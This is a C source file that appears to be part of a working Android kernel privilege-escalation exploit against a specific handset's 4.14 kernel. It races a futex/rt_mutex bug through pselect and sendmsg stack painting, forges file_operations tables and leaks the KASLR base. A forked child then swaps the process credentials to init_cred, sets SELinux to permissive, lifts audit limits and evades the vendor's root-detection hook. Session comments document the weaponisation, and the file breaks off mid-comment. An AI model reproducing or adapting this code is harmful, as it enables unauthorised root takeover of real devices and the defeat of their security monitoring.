#include "common.h"

#include <signal.h>

#define PSELECT_CFI_ROUTE_ATTEMPTS 24

atomic_int cfi_stage_done;
ssize_t cfi_write_ret = -1;
ssize_t cfi_read_ret = -1;
ssize_t cfi_read_slot_ret = -1;
ssize_t cfi_owner_ret = -1;
ssize_t cfi_restore_ret = -1;
uint64_t fops_before;
uint64_t fops_after;
int cfi_attempts;
int pipe_stage_attempts;
int cfi_dirty_seen;
int cfi_last_step;
int cfi_last_errno;
int kaslr_done;
int kaslr_step;
uint64_t kaslr_fops_alias;
uint64_t kaslr_open_ptr;
uint64_t kaslr_ioctl_ptr;
uint64_t kaslr_mmap_ptr;
uint64_t kaslr_release_ptr;
uint64_t kaslr_show_fdinfo_ptr;
uint64_t kaslr_base;
uint64_t kaslr_slide;
uint64_t kaslr_expected_ioctl;
uint64_t kaslr_expected_mmap;
uint64_t kaslr_expected_release;
uint64_t kaslr_expected_show_fdinfo;
uint64_t slide_bootid_before;
uint64_t slide_bootid_after;
uint64_t slide_bootid_want;
ssize_t slide_bootid_restore_ret = -1;

static int route_delay_usec(int attempt) {
  static const int delays[] = {
    50000, 30000, 70000, 10000, 100000, 150000, 20000, 120000,
  };

  int count = (int)(sizeof(delays) / sizeof(delays[0]));
  return delays[(attempt - 1) % count];
}

void fdset_put_word(fd_set *set, int word, uint64_t value) {
  unsigned long *bits = (unsigned long *)set;
  bits[word] = (unsigned long)value;
}

uint64_t fdset_get_word(const fd_set *set, int word) {
  const unsigned long *bits = (const unsigned long *)set;
  return bits[word];
}

void open_selected_fds(
    fd_set *in, fd_set *out, fd_set *ex, int read_fd, int write_fd) {
  int high_write = fcntl(write_fd, F_DUPFD, PSELECT_ROUTE_NFDS + 32);
  if (high_write < 0) {
    pr_warning("pselect F_DUPFD write errno=%d\n", errno);
    return;
  }
  for (int fd = 0; fd < PSELECT_ROUTE_NFDS; fd++) {
    if (FD_ISSET(fd, in) || FD_ISSET(fd, out) || FD_ISSET(fd, ex)) {
      dup2(high_write, fd);
    }
  }
  close(high_write);
  dup2(read_fd, PSELECT_ROUTE_NFDS - 1);
  FD_SET(PSELECT_ROUTE_NFDS - 1, ex);
}

void prepare_pselect_fdsets(fd_set *in, fd_set *out, fd_set *ex) {
  FD_ZERO(in);
  FD_ZERO(out);
  FD_ZERO(ex);

  /* 4.14 rt_mutex_waiter with PSELECT_WAITER_WORD_SHIFT=2:
   * waiter offset = (fd_set word - 2) * 8.
   * in[0..4]=waiter 0x00-0x28, out[0..4]=0x28-0x50, ex[0..4]=0x50-0x78.
   *   waiter 0x00 tree_entry  -> in[2]
   *   waiter 0x30 task        -> out[3]
   *   waiter 0x38 lock        -> out[4]
   *   waiter 0x40 prio        -> ex[0] */
  fdset_put_word(in, 2, fake_w0);
  fdset_put_word(in, 3, 0);
  fdset_put_word(in, 4, 0);
  fdset_put_word(out, 3, text_addr(INIT_TASK));
  fdset_put_word(out, 4, fake_lock);
  fdset_put_word(ex, 0, FAKE_WAITER_PRIO);
}

void do_pselect_fake_lock_route(void) {
  if (!page_base || !fake_lock || !fake_fops) {
    cfi_last_step = 30;
    cfi_last_errno = 0;
    pr_error("pselect route missing kernel page base=%016zx lock=%016zx fops=%016zx\n",
             page_base, fake_lock, fake_fops);
    return;
  }

  int calls = 0;
  int success = 0;
  int route_verified = 0;
  for (int route_attempt = 1; route_attempt <= PSELECT_CFI_ROUTE_ATTEMPTS;
       route_attempt++) {
    if (route_attempt != 1) {
      page_base = prepare_good_kernel_page(PAGE_PAYLOAD_FOPS);
      if (!page_base || !fake_lock || !fake_fops) {
        cfi_last_step = 34;
        cfi_last_errno = errno;
        pr_error("pselect retry page prepare failed attempt=%d base=%016zx "
                 "lock=%016zx fops=%016zx\n",
                 route_attempt, page_base, fake_lock, fake_fops);
        break;
      }
    }

    int pipefd[2];
    SYSCHK(pipe(pipefd));
    int high_read = fcntl(pipefd[0], F_DUPFD, PSELECT_ROUTE_NFDS + 16);
    if (high_read < 0) {
      cfi_last_step = 31;
      cfi_last_errno = errno;
      pr_error("pselect F_DUPFD read errno=%d\n", errno);
      close(pipefd[0]);
      close(pipefd[1]);
      break;
    }

    fd_set in;
    fd_set out;
    fd_set ex;
    prepare_pselect_fdsets(&in, &out, &ex);
    open_selected_fds(&in, &out, &ex, high_read, pipefd[1]);

    atomic_store(&consumer_calls, 0);
    atomic_store(&consumer_success, 0);
    atomic_store(&punch_consume_stop, 0);
    int delay_usec = route_delay_usec(route_attempt);
    atomic_store(&main_route_delay_usec, delay_usec);
    atomic_store(&punch_consume_go, route_attempt);

    struct timespec timeout = {
      .tv_sec = PSELECT_TIMEOUT_SEC,
      .tv_nsec = 0,
    };
    struct timespec *timeoutp = &timeout;

    errno = 0;
    int ret = pselect(PSELECT_ROUTE_NFDS, &in, &out, &ex, timeoutp, NULL);
    int saved_errno = errno;
    atomic_store(&punch_consume_go, 0);
    calls = atomic_load(&consumer_calls);
    success = atomic_load(&consumer_success);
    pr_info("pselect returned attempt=%d ret=%d errno=%d calls=%d success=%d delay=%d\n",
            route_attempt, ret, saved_errno, calls, success, delay_usec);

    int route_signal = calls > 0 && success > 0;
    if (route_signal) {
      if (try_cfi_stage()) {
        cfi_last_step = 0;
        route_verified = 1;
      } else if (!cfi_last_step) {
        cfi_last_step = 32;
      }
    } else if (!route_verified) {
      cfi_last_step = 33;
      cfi_last_errno = saved_errno;
    }

    close(high_read);
    close(pipefd[0]);
    close(pipefd[1]);

    if (route_verified || cfi_dirty_seen || !route_signal) {
      break;
    }
    pr_info("pselect cfi miss attempt=%d/%d step=%d errno=%d; refreshing FOPS page\n",
            route_attempt, PSELECT_CFI_ROUTE_ATTEMPTS, cfi_last_step,
            cfi_last_errno);
  }
  pr_info("pselect route done calls=%d success=%d step=%d errno=%d\n",
          calls, success, cfi_last_step, cfi_last_errno);
}

/* ---- sendmsg stack-paint route (RMX2063, session 20) ----
 * Geometry (disasm-verified on our binary): rt_waiter = E-0x190 (inlined
 * futex_wait_requeue_pi in do_futex), ___sys_sendmsg's sockaddr `address`
 * = E-0x168 = rt_waiter+0x28, iovstack = E-0x1e8 = rt_waiter-0x58.
 * msg_namelen=0x28 paints waiter+0x28..0x50 (pi_tree.rb_left, task, lock,
 * prio, deadline). msg_iovlen=8 (all zero-length iovs) makes
 * rw_copy_check_uvector's 0x80-byte copy zero waiter-0x58..waiter+0x28,
 * i.e. tree_entry AND pi_tree_entry become {0,0,0} so rtmutex's dequeue
 * steps stay benign (smt878u main.c:579-584 � the futex residue does NOT
 * reliably hold RB_CLEAR_NODE).
 * Vehicle (smt878u main.c:586-596): AF_UNIX SOCK_STREAM rejects msg_name
 * (-EISCONN, errno 106 � hit in run 1); AF_UNIX SOCK_SEQPACKET zeroes
 * msg_namelen only AFTER move_addr_to_kernel copied it, then blocks in
 * sock_alloc_send_pskb once the sndbuf is exhausted. W stays blocked
 * forever; the consumer and the CFI stage are driven by the main thread. */
int paint_sv[2] = {-1, -1};

void prestage_sendmsg_paint_socket(void) {
  if (paint_sv[0] >= 0) {
    return;
  }
  SYSCHK(socketpair(AF_UNIX, SOCK_SEQPACKET | SOCK_CLOEXEC, 0, paint_sv));
  int want = 4096;
  SYSCHK(setsockopt(paint_sv[1], SOL_SOCKET, SO_SNDBUF, &want, sizeof(want)));
  /* Exhaust sv[1]'s sndbuf (peer never reads) so the paint sendmsg blocks. */
  int fl = fcntl(paint_sv[1], F_GETFL, 0);
  SYSCHK(fcntl(paint_sv[1], F_SETFL, fl | O_NONBLOCK));
  static unsigned char fill[1024];
  memset(fill, 0x5a, sizeof(fill));
  int total = 0;
  for (int i = 0; i < 4096; i++) {
    ssize_t w = send(paint_sv[1], fill, sizeof(fill), MSG_NOSIGNAL);
    if (w <= 0) {
      break;
    }
    total += (int)w;
  }
  SYSCHK(fcntl(paint_sv[1], F_SETFL, fl));
  pr_info("paint socket ready fd=%d prefill=%d bytes\n", paint_sv[1], total);
}

/* Runs on the W thread after the futex timeout return. Must be the next
 * syscall after the futex; arms the consumer, then blocks forever inside
 * sendmsg (frame + paint stay alive). Never returns.
 *
 * Session 21 probe knobs (defaults keep the session-20 weapon shape):
 *   GHOSTLOCK_PAINT_LOCK_DELTA � hex delta added to waiter->lock
 *     (SCRATCH probe: 0x1cb0 = SCRATCH_OFF-LOCK_OFF -> zero rt_mutex)
 *   GHOSTLOCK_PAINT_TASK � fake (default) | init | null -> waiter->task
 *   GHOSTLOCK_PAINT_PRIO � hex waiter->prio (default 0x7fffffff weapon) */
void sendmsg_paint_waiter_arm(void) {
  if (paint_sv[0] < 0) {
    prestage_sendmsg_paint_socket();
  }

  unsigned long lock_delta = env_hex("GHOSTLOCK_PAINT_LOCK_DELTA", 0);
  const char *task_mode = env_str("GHOSTLOCK_PAINT_TASK", "fake");
  uint32_t paint_prio = (uint32_t)env_hex("GHOSTLOCK_PAINT_PRIO", 0x7fffffffU);
  uint64_t paint_task = fake_task;
  if (!strcmp(task_mode, "init")) {
    paint_task = text_addr(INIT_TASK);
  } else if (!strcmp(task_mode, "null")) {
    paint_task = 0;
  }
  uint64_t paint_lock = fake_lock + lock_delta;

  unsigned char paint[PAINT_NAMLEN];
  memset(paint, 0, sizeof(paint));
  put64(paint, 0x00, 0);                 /* waiter->pi_tree_entry.rb_left */
  put64(paint, PAINT_TASK_OFF, paint_task); /* waiter->task (setprio fast path) */
  put64(paint, PAINT_LOCK_OFF, paint_lock); /* waiter->lock */
  put32(paint, PAINT_PRIO_OFF, paint_prio); /* weapon: always opens gate 1135 */
  put64(paint, PAINT_DEADLINE_OFF, 0);
  /* Log BEFORE arming the consumer: once the walk spins (freeze case)
   * fsync would wedge; with the walk completing (probe green) this line
   * is already durable. */
  pr_info("paint arm: lock=%016zx delta=%lx task_mode=%s task=%016llx "
          "prio=%x\n",
          (size_t)paint_lock, lock_delta, task_mode,
          (unsigned long long)paint_task, paint_prio);

  /* 8 zero-length iovs: the kernel copies the 0x80-byte iovstack over
   * waiter-0x58..waiter+0x28, zeroing tree_entry/pi_tree_entry. */
  struct iovec iov[8];
  memset(iov, 0, sizeof(iov));
  struct msghdr msg;
  memset(&msg, 0, sizeof(msg));
  msg.msg_name = paint;
  msg.msg_namelen = PAINT_NAMLEN;
  msg.msg_iov = iov;
  msg.msg_iovlen = 8;

  atomic_store(&consumer_calls, 0);
  atomic_store(&consumer_success, 0);
  atomic_store(&punch_consume_stop, 0);
  atomic_store(&main_route_delay_usec, 0);
  atomic_store(&punch_consume_go, 1);

  /* blocks forever; frame (and paint) stays alive */
  long ret = syscall(SYS_sendmsg, paint_sv[1], &msg, 0);
  pr_info("paint sendmsg UNEXPECTEDLY returned ret=%ld errno=%d\n", ret, errno);
}

/* Main-thread side of the paint route: W is (hopefully) blocked forever in
 * sendmsg with the paint live; the consumer spins sched_setattr(W) and each
 * call drives the PI chain walk. Wait for the futex timeout window, then
 * attempt the CFI stage. */
void finish_sendmsg_paint_route(void) {
  if (!page_base || !fake_lock || !fake_fops) {
    cfi_last_step = 30;
    cfi_last_errno = 0;
    pr_error("paint route missing kernel page base=%016zx lock=%016zx fops=%016zx\n",
             page_base, fake_lock, fake_fops);
    return;
  }

  int wait_ms = (ROUTE_WAIT_SECONDS + 6) * 1000;
  int calls = 0;
  int success = 0;
  /* Session 26: poll at 20 ms -- the 723-erase leaves fake_fops->llseek
   * pointing at RW .data (the landmine) until repair_fake_fops_llseek()
   * runs, so every second of sleep() here is a second of system-wide
   * lseek-on-ashmem = panic exposure. */
  for (int waited = 0; waited < wait_ms; waited += 20) {
    calls = atomic_load(&consumer_calls);
    success = atomic_load(&consumer_success);
    if (success > 0) {
      break;
    }
    usleep(20000);
  }
  calls = atomic_load(&consumer_calls);
  success = atomic_load(&consumer_success);
  pr_info("paint window finished calls=%d success=%d\n", calls, success);

  int route_signal = calls > 0 && success > 0;
  if (!route_signal) {
    /* Freeze case (585 spin on non-zero word): the consumer burns CPU with
     * pi_lock held in a retry loop and f2fs writeback starves. Further
     * pr_* lines must not block on fsync � degrade to write-only so the
     * peek report still reaches the log (device stays up; adb reads the
     * page-cache view fine). */
    if (!g_log_nofsync) {
      g_log_nofsync = 1;
      pr_info("paint freeze detected: log degrades to nofsync\n");
    }
  }
  if (route_signal) {
    if (try_cfi_stage()) {
      cfi_last_step = 0;
    } else if (!cfi_last_step) {
      cfi_last_step = 32;
    }
  } else {
    cfi_last_step = 33;
    cfi_last_errno = ETIMEDOUT;
  }
  dump_reclaim_page_peek();
  pr_info("paint route done calls=%d success=%d step=%d errno=%d\n",
          calls, success, cfi_last_step, cfi_last_errno);
}

/* Session 26 preflight: exercise the ASHMEM_SET_NAME blob machinery on a
 * NORMAL (unhijacked) ashmem fd BEFORE the race.  The ioctl handler is the
 * same function the hijacked path uses, so a panic here isolates the
 * vehicle's ioctl chain from the hijacked-fops read/write entirely. */
void preflight_cfi_vehicle(void) {
  pr_info("preflight: helper=%s exists=%d cfi vehicle=rawmidi-write\n",
          "/data/local/tmp/gmph2",
          access("/data/local/tmp/gmph2", X_OK) == 0);
}

int repair_fake_fops_llseek(int fd) {
  uint64_t llseek = text_addr(NOOP_LLSEEK);
  uint64_t after = 0;
  uintptr_t slot = fake_fops + FOPS_LLSEEK_OFF;
  ssize_t wr = configfs_write_once(fd, slot, &llseek, sizeof(llseek));
  ssize_t rd = configfs_read_once(fd, slot, &after, sizeof(after));
  return wr == (ssize_t)sizeof(llseek) &&
         rd == (ssize_t)sizeof(after) &&
         after == llseek;
}

int refresh_fake_fops_text(int fd) {
  struct fops_slot {
    size_t off;
    uint64_t value;
  } slots[] = {
    {FOPS_READ_OFF, text_addr(CONFIGFS_READ_BIN_FILE)},
    {FOPS_WRITE_OFF, text_addr(CONFIGFS_WRITE_BIN_FILE)},
    {FOPS_IOCTL_OFF, text_addr(ASHMEM_IOCTL)},
    {FOPS_COMPAT_IOCTL_OFF, text_addr(ASHMEM_COMPAT_IOCTL)},
    {FOPS_MMAP_OFF, text_addr(ASHMEM_MMAP)},
    {FOPS_OPEN_OFF, text_addr(ASHMEM_OPEN)},
    {FOPS_RELEASE_OFF, text_addr(ASHMEM_RELEASE)},
    {FOPS_SPLICE_READ_OFF, text_addr(GENERIC_FILE_SPLICE_READ)},
  };

  for (size_t i = 0; i < sizeof(slots) / sizeof(slots[0]); i++) {
    uintptr_t target = fake_fops + slots[i].off;
    if (kernel_write_data(fd, target, &slots[i].value,
        sizeof(slots[i].value)) !=
        (ssize_t)sizeof(slots[i].value)) {
      return 0;
    }
  }
  return 1;
}

int leak_kernel_base(int fd) {
  kaslr_fops_alias = p0_data_alias(ASHMEM_FOPS);
  kaslr_open_ptr = kernel_read64(fd, kaslr_fops_alias + FOPS_OPEN_OFF);
  kaslr_ioctl_ptr = kernel_read64(fd, kaslr_fops_alias + FOPS_IOCTL_OFF);
  kaslr_mmap_ptr = kernel_read64(fd, kaslr_fops_alias + FOPS_MMAP_OFF);
  kaslr_release_ptr = kernel_read64(fd, kaslr_fops_alias + FOPS_RELEASE_OFF);
  kaslr_show_fdinfo_ptr = 0;

  if (!is_kernel_ptr(kaslr_open_ptr) || !is_kernel_ptr(kaslr_ioctl_ptr) ||
      !is_kernel_ptr(kaslr_mmap_ptr) || !is_kernel_ptr(kaslr_release_ptr)) {
    kaslr_step = 1;
    return 0;
  }

  kaslr_base = kaslr_open_ptr - (ASHMEM_OPEN - KIMAGE_TEXT_BASE);
  kaslr_slide = kaslr_base - KIMAGE_TEXT_BASE;
  kaslr_done = 1;
  kaslr_expected_ioctl = text_addr(ASHMEM_IOCTL);
  kaslr_expected_mmap = text_addr(ASHMEM_MMAP);
  kaslr_expected_release = text_addr(ASHMEM_RELEASE);
  kaslr_expected_show_fdinfo = 0;

  if (kaslr_ioctl_ptr != kaslr_expected_ioctl ||
      kaslr_mmap_ptr != kaslr_expected_mmap ||
      kaslr_release_ptr != kaslr_expected_release) {
    kaslr_done = 0;
    kaslr_step = 2;
    return 0;
  }

  if (!refresh_fake_fops_text(fd)) {
    kaslr_done = 0;
    kaslr_step = 3;
    return 0;
  }

  kaslr_step = 0;
  return 1;
}

int restore_slide_boot_id(int fd) {
  uintptr_t boot_id_data = SLIDE_RANDOM_BOOT_ID_DATA;
  slide_bootid_want = slide_canon_addr(SLIDE_SYSCTL_BOOTID);
  configfs_read_once(
      fd, boot_id_data, &slide_bootid_before, sizeof(slide_bootid_before));
  slide_bootid_restore_ret =
    configfs_write_once(
        fd, boot_id_data, &slide_bootid_want, sizeof(slide_bootid_want));
  configfs_read_once(
      fd, boot_id_data, &slide_bootid_after, sizeof(slide_bootid_after));
  pr_info("slide restore boot_id data pid=%d ret=%zd before=%016llx "
          "want=%016llx after=%016llx errno=%d\n",
          getpid(), slide_bootid_restore_ret,
          (unsigned long long)slide_bootid_before,
          (unsigned long long)slide_bootid_want,
          (unsigned long long)slide_bootid_after, errno);
  return slide_bootid_restore_ret == (ssize_t)sizeof(slide_bootid_want) &&
         slide_bootid_after == slide_bootid_want;
}

int install_child_root(int fd) {
  return install_pipe_physrw(fd) && install_android_root(fd);
}

/* =====================================================================
 * Session 27: WRITE-ONLY init_cred root (GHOSTLOCK_ROOT_MODE=initcred,
 * the new default).  Zero kernel reads: the task_struct VA of the
 * ghost main process comes from the pre-race kgsl task leak (s28 v7,
 * own-pid-gated freed stacks).
 *
 * Session 28 weapon-1 PROVED the chain end-to-end (kernel-confirmed
 * "oplus_root_check_succ ... curr_uid@@0 curr_euid@@0 curr_fsuid@@0")
 * -- and exposed the last obstacle: the OPLUS_ROOT_CHECK syscall
 * wrapper (el0_svc wraps EVERY native syscall in oplus_root_check,
 * 0xffffff80080a229c).  It snapshots the CALLER's cred->{uid,euid,
 * fsuid} before the syscall, runs it, and a uid transition inside one
 * syscall means "escalation": oplus_root_check_succ ->
 * kevent_send_to_user (init SIGKILLs the whole tree ~5s later) +
 * msleep(5000) inside the offending syscall + oplus_root_reboot ->
 * do_group_exit(SIGKILL).  Weapon-1 died exactly there: the main
 * process wrote its OWN task->cred inside its own pwrite64.
 *
 * Session 28 FINAL design -- the sacrifice writer: FORK a child that
 * inherits the hijacked vehicle fd and performs the three writes on
 * the PARENT's task_struct slots.  The wrapper only inspects the
 * CALLER's own cred, which the child never modifies (uid 2000 before
 * == after every one of its syscalls -> no detection, no kevent, no
 * kill); the parent's first post-write syscall snapshots uid==0 and
 * takes the wrapper's "was already root" early-out (x19==0), the same
 * path every kernel-thread syscall takes.  No single syscall ever
 * observes a uid transition.
 *
 * NOTE (w3 lesson): the is_unlocked() flag that also short-circuits
 * the wrapper sits in __ro_after_init [0xffffff8009e4ea51,
 * 0xffffff8009e53450] -- writing it PANICS (strict ro-after-init).
 * Do not touch it; the child-writer needs nothing of the sort.
 *
 * Writes (performed by the forked writer on the parent's task):
 *   1. selinux_state.enforcing (BYTE at state+1) := 0 -> permissive
 *      (init_cred carries the kernel sid)
 *   2. main_task->real_cred (0x7f8) := kaslr_image_addr(INIT_CRED)
 *   3. main_task->cred      (0x800) := kaslr_image_addr(INIT_CRED)
 *
 * init_cred (rela-verified): usage=4, uid/gid=0, caps=0x3fffffffff,
 * user=&root_user, user_ns=&init_user_ns, group_info=&init_groups,
 * security=runtime kernel sid.  Verification (getuid/setuid/setgid)
 * runs in the PARENT after the writer exits -- with uid already 0
 * every parent syscall takes the wrapper's was-root early-out.
 * ===================================================================== */
int initcred_rooted;
int initcred_selinux_written;
int initcred_cred_written;
int initcred_realcred_written;
/* Session 28 diagnostics: the rooted process died of SIGABRT right
 * after the cred swap in w5/w6/w7 with every post-swap log line
 * missing (the syscalls ran -- kernel AVCs prove it).  Raw-syscall
 * logging + a signal catcher bypass glibc stdio entirely so the
 * post-swap tail becomes observable. */
static int g_rawdiag_fd = -1;

static void rawdiag_open(void) {
  if (g_rawdiag_fd >= 0) {
    return;
  }
  /* 4th argument is the MODE -- w8's `| 0666` typo OR'ed the mode into
   * the flags (fd came back unwriteable, EBADF on every write, size 0:
   * all w8 diagnostics went nowhere). */
  g_rawdiag_fd = open("/data/local/tmp/s28_rawdiag.txt",
                      O_CREAT | O_TRUNC | O_WRONLY | O_CLOEXEC, 0600);
}

static void rawdiag(const char *s) {
  if (g_rawdiag_fd < 0) {
    return;
  }
  syscall(SYS_write, g_rawdiag_fd, s, strlen(s));
}

static void rawdiag_int(const char *tag, long v) {
  char buf[96];
  int n = snprintf(buf, sizeof(buf), "%s%ld\n", tag, v);
  if (n > 0 && g_rawdiag_fd >= 0) {
    syscall(SYS_write, g_rawdiag_fd, buf, (size_t)n);
  }
}

static void initcred_signal_catcher(int sig, siginfo_t *info, void *uctx) {
  /* Raw syscalls only: glibc is not reentrant here.  Dump the signal,
   * the fault PC and the arm64 frame-pointer chain (x29-linked) so the
   * abort site can be symbolized offline. */
  char buf[160];
  int n;
  int out = g_rawdiag_fd >= 0 ? g_rawdiag_fd : 2;
  n = snprintf(buf, sizeof(buf), "FATAL-SIGNAL %d code=%d addr=%p\n", sig,
               info ? info->si_code : -1, info ? info->si_addr : NULL);
  syscall(SYS_write, out, buf, (size_t)(n > 0 ? n : 0));

  ucontext_t *uc = (ucontext_t *)uctx;
  if (uc) {
    uint64_t pc = uc->uc_mcontext.pc;
    uint64_t lr = 0;
    uint64_t fp = 0;
#ifdef __aarch64__
    lr = uc->uc_mcontext.regs[30];
    fp = uc->uc_mcontext.regs[29];
#endif
    n = snprintf(buf, sizeof(buf), "pc=%016llx lr=%016llx fp=%016llx\n",
                 (unsigned long long)pc, (unsigned long long)lr,
                 (unsigned long long)fp);
    syscall(SYS_write, out, buf, (size_t)(n > 0 ? n : 0));
    for (int i = 0; i < 12 && fp; i++) {
      uint64_t *fpp = (uint64_t *)fp;
      uint64_t next = fpp[0];
      uint64_t ret = fpp[1];
      if (!ret) {
        break;
      }
      n = snprintf(buf, sizeof(buf), "frame%d pc=%016llx\n", i,
                   (unsigned long long)ret);
      syscall(SYS_write, out, buf, (size_t)(n > 0 ? n : 0));
      if (next <= fp) {
        break;
      }
      fp = next;
    }
  }
  syscall(SYS_exit, 66);
}

static void install_initcred_signal_catchers(void) {
  struct sigaction sa;
  memset(&sa, 0, sizeof(sa));
  sa.sa_sigaction = initcred_signal_catcher;
  sa.sa_flags = SA_RESETHAND | SA_SIGINFO;
  sigemptyset(&sa.sa_mask);
  sigaction(SIGABRT, &sa, NULL);
  sigaction(SIGSEGV, &sa, NULL);
  sigaction(SIGBUS, &sa, NULL);
  sigaction(SIGILL, &sa, NULL);
  sigaction(SIGFPE, &sa, NULL);
}

int initcred_writer_pid;
int initcred_writer_status;
int initcred_verify_uid;
int initcred_verify_setuid;
int initcred_verify_setgid;

static int initcred_writer_child(int fd, uintptr_t enforcing_va,
                                 uintptr_t real_slot, uintptr_t cred_slot,
                                 uint64_t init_cred_va) {
  int ok = 1;
  uint8_t permissive = 0;
  uint32_t backlog_limit = 0x1000000;
  uint32_t zero32 = 0;

  /* w5 lesson: kernel_t + permissive makes every parent syscall emit
   * AVC denials; when the audit backlog (limit 64) fills,
   * audit_log_start sleeps up to 60s inside the stalled syscall.
   * Lift the limit / disable the wait and rate gates FIRST (plain RW
   * .data ints; these writes do not change our own uid so the
   * OPLUS_ROOT_CHECK wrapper ignores them). */
  ssize_t w_ab = configfs_write_once(fd, kaslr_image_addr(AUDIT_BACKLOG_LIMIT),
                                     &backlog_limit, 4);
  pr_info("initcred[writer]: audit backlog_limit ret=%zd errno=%d\n", w_ab,
          errno);
  ok = ok && w_ab == 4;
  ssize_t w_aw = configfs_write_once(
      fd, kaslr_image_addr(AUDIT_BACKLOG_WAIT_TIME), &zero32, 4);
  pr_info("initcred[writer]: audit backlog_wait ret=%zd errno=%d\n", w_aw,
          errno);
  ok = ok && w_aw == 4;
  ssize_t w_ar =
      configfs_write_once(fd, kaslr_image_addr(AUDIT_RATE_LIMIT), &zero32, 4);
  pr_info("initcred[writer]: audit rate_limit ret=%zd errno=%d\n", w_ar,
          errno);
  ok = ok && w_ar == 4;

  pr_info("initcred[writer]: selinux write va=%016zx (state+1 byte)\n",
          (size_t)enforcing_va);
  ssize_t w_se = configfs_write_once(fd, enforcing_va, &permissive, 1);
  pr_info("initcred[writer]: selinux write ret=%zd errno=%d\n", w_se, errno);
  ok = ok && w_se == 1;

  pr_info("initcred[writer]: real_slot=%016zx cred_slot=%016zx "
          "init_cred=%016llx\n",
          (size_t)real_slot, (size_t)cred_slot,
          (unsigned long long)init_cred_va);
  ssize_t w_rc = configfs_write_once(fd, real_slot, &init_cred_va, 8);
  pr_info("initcred[writer]: real_cred write ret=%zd errno=%d\n", w_rc, errno);
  ok = ok && w_rc == 8;
  ssize_t w_cr = configfs_write_once(fd, cred_slot, &init_cred_va, 8);
  pr_info("initcred[writer]: cred write ret=%zd errno=%d\n", w_cr, errno);
  ok = ok && w_cr == 8;
  return ok;
}

int try_root_initcred(int fd) {
  initcred_rooted = 0;
  initcred_selinux_written = 0;
  initcred_cred_written = 0;
  initcred_realcred_written = 0;
  initcred_writer_pid = -1;
  initcred_writer_status = -1;
  initcred_verify_uid = -1;
  initcred_verify_setuid = -1;
  initcred_verify_setgid = -1;

  if (!kaslr_done) {
    pr_info("initcred: kaslr not ready\n");
    return 0;
  }
  if (!g_main_task) {
    pr_info("initcred: no leaked task VA (task leak failed)\n");
    return 0;
  }

  uintptr_t enforcing_va = data_addr(SELINUX_STATE) + SELINUX_ENFORCING_BYTE_OFF;
  uint64_t init_cred_va = kaslr_image_addr(INIT_CRED);
  uintptr_t real_slot = g_main_task + TASK_REAL_CRED_OFF;
  uintptr_t cred_slot = g_main_task + TASK_CRED_OFF;
  pr_info("initcred: task=%016zx real_slot=%016zx cred_slot=%016zx "
          "init_cred=%016llx enforcing=%016zx\n",
          (size_t)g_main_task, (size_t)real_slot, (size_t)cred_slot,
          (unsigned long long)init_cred_va, (size_t)enforcing_va);

  /* Fork the sacrifice writer (see the block comment): the child
   * inherits the hijacked vehicle fd (struct file keeps its forged
   * f_op across fork) and writes the PARENT's cred slots -- its own
   * cred never changes, so the OPLUS_ROOT_CHECK wrapper observes no
   * uid transition in any of the child's syscalls.
   *
   * W4 lesson: the parent must make ZERO syscalls while the writer
   * swaps its cred -- the wrapper snapshots cred->{uid,euid,fsuid} at
   * syscall ENTRY and compares at EXIT, so ANY syscall that blocks
   * across the swap (w4: the wait4/waitpid, syscall 260) observes
   * 2000->0 and fires the escalation kill.  Synchronize through a
   * MAP_SHARED flag with a pure USERSPACE spin: no syscall entry, no
   * snapshot, nothing to compare.  After the flag the parent's first
   * syscall snapshots uid==0 and takes the was-root early-out. */
  volatile int *sync_flag = mmap(NULL, sizeof(int), PROT_READ | PROT_WRITE,
                                 MAP_SHARED | MAP_ANONYMOUS, -1, 0);
  if (sync_flag == MAP_FAILED) {
    pr_info("initcred: sync flag mmap failed errno=%d\n", errno);
    return 0;
  }
  *sync_flag = 0;
  rawdiag_open();
  install_initcred_signal_catchers();
  rawdiag("pre-fork diagnostics armed\n");
  pid_t wr = fork();
  if (wr < 0) {
    pr_info("initcred: writer fork failed errno=%d\n", errno);
    return 0;
  }
  if (wr == 0) {
    int ok = initcred_writer_child(fd, enforcing_va, real_slot, cred_slot,
                                   init_cred_va);
    /* plain store + exit_group: the writer's own cred is untouched
     * (uid 2000 throughout), and a dying task never returns to the
     * wrapper's post-compare. */
    *sync_flag = ok ? 2 : 1;
    _exit(ok ? 0 : 1);
  }
  initcred_writer_pid = wr;
  int spins = 0;
  while (__atomic_load_n(sync_flag, __ATOMIC_ACQUIRE) == 0) {
    if (++spins > 300000000) {
      break; /* ~seconds of yields; writer wedged -> give up */
    }
    __asm__ volatile("yield" ::: "memory");
  }
  int wok = *sync_flag == 2;
  initcred_selinux_written = wok;
  initcred_realcred_written = wok;
  initcred_cred_written = wok;

  /* Reap the writer ONLY NOW: with uid already 0 every parent syscall
   * (wait4 included) snapshots 0 and takes the was-root early-out. */
  int st = 0;
  if (waitpid(wr, &st, WNOHANG) < 0) {
    pr_info("initcred: writer waitpid errno=%d\n", errno);
  }
  initcred_writer_status = st;
  pr_info("initcred: writer pid=%d spins=%d flag=%d ok=%d\n", wr, spins,
          *sync_flag, wok);
  munmap((void *)sync_flag, sizeof(int));
  if (!wok) {
    return 0;
  }

  /* In-parent verification: current_cred() now resolves through the
   * swapped pointer for THIS thread.  getuid/geteuid/getgid only --
   * w9/w10 backtrace PROVED that calling setgid()/setuid() here is
   * fatal: glibc's NPTL __nptl_setxid broadcasts the setxid command
   * to EVERY thread, and each thread executes the syscall with ITS
   * OWN task->cred; the W-thread (blocked in sendmsg) still carries
   * the old uid-2000 cred -> its setgid(0) returns EPERM ->
   * setxid_error() -> abort() (SIGABRT, w5-w9's "Aborted").  The
   * swap already makes this thread uid 0; getuid()==0 is the proof,
   * and every syscall here snapshots uid==0 -> was-root early-out. */
  rawdiag("post-swap verify begin\n");
  initcred_verify_uid = (int)getuid();
  rawdiag_int("getuid=", (long)initcred_verify_uid);
  errno = 0;
  initcred_verify_setgid = (int)getegid();
  rawdiag_int("getegid=", (long)initcred_verify_setgid);
  rawdiag_int("getegid_errno=", (long)errno);
  errno = 0;
  initcred_verify_setuid = (int)geteuid();
  rawdiag_int("geteuid=", (long)initcred_verify_setuid);
  rawdiag_int("geteuid_errno=", (long)errno);
  initcred_rooted = initcred_verify_uid == 0 &&
                    initcred_verify_setgid == 0 &&
                    initcred_verify_setuid == 0;
  rawdiag_int("rooted=", (long)initcred_rooted);
  pr_info("initcred: verify uid=%d egid=%d euid=%d rooted=%d\n",
          initcred_verify_uid, initcred_verify_setgid,
          initcred_verify_setuid, initcred_rooted);
  rawdiag("verify end\n");
  return initcred_rooted;
}

/* Session 26 dual umh trigger:
